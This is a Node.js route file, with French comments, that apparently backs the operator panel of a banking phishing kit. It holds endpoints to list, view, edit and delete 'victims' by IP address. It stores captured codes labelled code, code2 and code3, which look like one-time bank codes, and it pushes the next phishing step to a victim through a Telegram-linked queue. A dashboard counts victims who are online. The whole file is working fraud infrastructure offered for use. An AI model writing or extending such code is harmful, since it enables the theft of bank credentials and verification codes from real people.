'use strict';
/**
 * routes/hwk-api.js — endpoints AJAX du panneau (ex to.php, editrow.php,
 * getuserdata.php, removerow.php, …)
 */
const fs = require('fs');
const path = require('path');
const util = require('../lib/util');
const page = require('../lib/page');
const db = require('../lib/db');
const ui = require('../lib/panel-ui');
const cfg = require('../lib/config');
const store = require('../lib/store');
const tgHook = require('../lib/tg-hook');
const tg = require('../lib/tg');

const need = (req, res, S) => {
  if (S.loggedin && S.id) return true;
  page.json(res, { error: 'auth' }, 401);
  return false;
};

/* pousser une étape */
async function to(req, res, S) {
  if (!need(req, res, S)) return;
  const ip = util.cleanIp(req.body.ip || '');
  const step = String(req.body.to || '');
  if (!ip || !step) return page.json(res, { error: 'ip/to manquant' }, 400);
  await tg.pushStep(ip, step);            /* attendu : la file doit être écrite */
  page.text(res, 'success');
}

async function editrow(req, res, S) {
  if (!need(req, res, S)) return;
  const row = (await db.getData('data', { id: req.body.rowid }))[0];
  if (!row) return page.json(res, { message: 'No data provided' }, 400);

  let stored = {};
  try { stored = JSON.parse(row.data || '{}') || {}; } catch { stored = {}; }

  ['code', 'code2', 'code3'].forEach((k) => {
    if (!(k in (req.body || {}))) return;
    const val = String(req.body[k] || '').trim();
    if (val) stored[k] = val; else delete stored[k];
  });
  if (req.body.del_image) delete stored.image;

  const file = (req.files || {}).file;
  if (file && file.name) {
    const ext = (path.extname(file.name) || '.png').toLowerCase();
    const name = Date.now() + '-' + util.uniqid() + ext;
    fs.writeFileSync(path.join(cfg.uploadDir, name), file.data);
    stored.image = '/checkout/hwk/upload/' + name;
  }

  await db.updateData('data', { data: JSON.stringify(stored) }, { id: row.id });
  page.json(res, { message: 'Updated successfully!' });
}

async function getinfos(req, res, S) {
  if (!need(req, res, S)) return;
  const row = (await db.getData('data', { id: req.body.id }))[0];
  if (!row) return page.json(res, { message: 'No data provided' }, 400);
  page.json(res, require('./secure').safeJson(row.data));
}

async function getuserinfos(req, res, S) {
  if (!need(req, res, S)) return;
  const user = await db.getUser(req.body.id);
  if (!user) return page.json(res, { message: 'No data provided' }, 400);
  page.json(res, { id: user.id, username: user.username, role: user.role, created_at: user.created_at });
}

async function getuserdata(req, res, S) {
  if (!need(req, res, S)) return;
  const ip = util.cleanIp(req.query.ip || req.body.ip || '');
  const row = ip ? (await db.getData('data', { ip }))[0] : null;
  if (!row) return page.json(res, null);

  const visitor = ip ? (await db.getData('visitors', { ip }) || [])[0] : null;
  page.json(res, {
    id: row.id,
    ip: row.ip,
    bnk: row.bnk,
    online: Boolean(visitor && ui.online(visitor.last_activity)),
    page: (visitor && visitor.page) || '',
    results: ui.results(row.results),
    controls: ui.controls(row.ip, String(row.bnk || '').toLowerCase()),
  });
}

const getdata = async (req, res, S) => {
  if (!need(req, res, S)) return;
  page.json(res, { data: await db.getData('data') });
};

const getvictims = async (req, res, S) => {
  if (!need(req, res, S)) return;
  page.json(res, { data: await db.getData('data') });
};

const getvisitors = async (req, res, S) => {
  if (!need(req, res, S)) return;
  page.json(res, { data: await db.getData('visitors') });
};

const getdash = async (req, res, S) => {
  if (!need(req, res, S)) return;
  const all = await db.getData('data');
  const vis = await db.getData('visitors');
  page.json(res, {
    stats: {
      victims: new Set(all.map((r) => r.ip)).size,
      online: vis.filter((v) => ui.online(v.last_activity)).length,
      offline: vis.filter((v) => !ui.online(v.last_activity)).length,
      records: all.length,
    },
  });
};

const removerow = async (req, res, S) => {
  if (!need(req, res, S)) return;
  const row = (await db.getData('data', { id: req.body.id }))[0];
  if (!row) return page.text(res, 'error');
  await db.deleteData('data', { id: row.id });
  page.text(res, 'success');
};

const removeall = async (req, res, S) => {
  if (!need(req, res, S)) return;
  await store.clearAll();
  page.text(res, 'success');
};

const removevictim = async (req, res, S) => {
  if (!need(req, res, S)) return;
  await db.deleteData('data', { ip: req.body.ip });
  await db.deleteData('visitors', { ip: req.body.ip });
  page.text(res, 'success');
};

const removeuser = async (req, res, S) => {
  if (!need(req, res, S)) return;
  await db.deleteData('users', { id: req.body.id });
  page.text(res, 'success');
};

/* webhook Telegram (appelé par Telegram) */
async function webhook(req, res, S) {
  if (req.params.secret !== cfg.tgWebhookSecret) return page.text(res, 'forbidden', 403);
  let update = {};
  try { update = JSON.parse(req.raw || '{}'); } catch { update = {}; }
  try { await tgHook.handleUpdate(update, req); } catch (e) { console.error('webhook', e); }
  page.text(res, 'ok');
}

/* actions de la page de réglages */
async function settingsAction(req, res, S) {
  if (!S.loggedin) return page.redirect(res, 'index.php');
  const what = String(req.query.do || '');
  let info = 'action inconnue';
  if (what === 'set') {
    const out = await tgHook.setWebhook(cfg.publicUrl);
    info = JSON.stringify(out, null, 2);
  } else if (what === 'info') {
    info = JSON.stringify(await tg.api('getWebhookInfo', {}), null, 2);
  } else if (what === 'del') {
    info = JSON.stringify(await tg.api('deleteWebhook', { drop_pending_updates: true }), null, 2);
  }
  page.redirect(res, 'settings.php?info=' + encodeURIComponent(info));
}

module.exports = {
  to, editrow, getinfos, getuserinfos, getuserdata, getdata, getvictims, getvisitors,
  getdash, removerow, removeall, removevictim, removeuser, webhook, settingsAction,
};
